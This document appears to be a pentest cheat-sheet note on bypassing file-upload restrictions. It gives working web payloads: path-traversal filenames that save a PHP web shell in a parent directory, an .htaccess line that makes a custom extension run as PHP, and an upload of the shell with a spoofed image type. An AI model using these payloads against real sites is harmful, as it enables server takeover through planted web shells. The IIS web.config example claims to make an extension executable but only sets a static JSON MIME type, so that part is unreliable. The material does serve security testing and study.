---
tags:
  - web
  - file-upload
  - waf-bypass
  - apache
---
# File Upload - Path Traversal & Blacklist Bypasses (`.htaccess`, `web.config`)

## Bypassing Non-Executable Upload Directories
If the upload folder blocks script execution, use path traversal inside the `filename` field to save the web shell in a parent directory:
```http
Content-Disposition: form-data; name="avatar"; filename="../exploit.php"
```
If `../` is blocked or stripped, try URL-encoding the slash:
```http
Content-Disposition: form-data; name="avatar"; filename="..%2fexploit.php"
```

## Bypassing Extension Blacklists via Server Config
When dangerous extensions like `.php` are blacklisted, upload a server configuration file to map a custom extension as executable code:

- **Apache (`.htaccess`):**
  ```apache
  AddType application/x-httpd-php .shell
  ```
- **Windows / IIS (`web.config`):**
  ```xml
  <staticContent>
    <mimeMap fileExtension=".json" mimeType="application/json" />
  </staticContent>
  ```

After uploading `.htaccess`, upload your web shell using the newly mapped extension:
```http
Content-Disposition: form-data; name="avatar"; filename="shell.shell"
Content-Type: image/png
```

## Related
- [[File Upload - Static Handling & Content-Type Bypass]]
- [[File Upload - Magic Bytes & Polyglots (exiftool)]]
- [[Path Traversal & Access Control Basics]]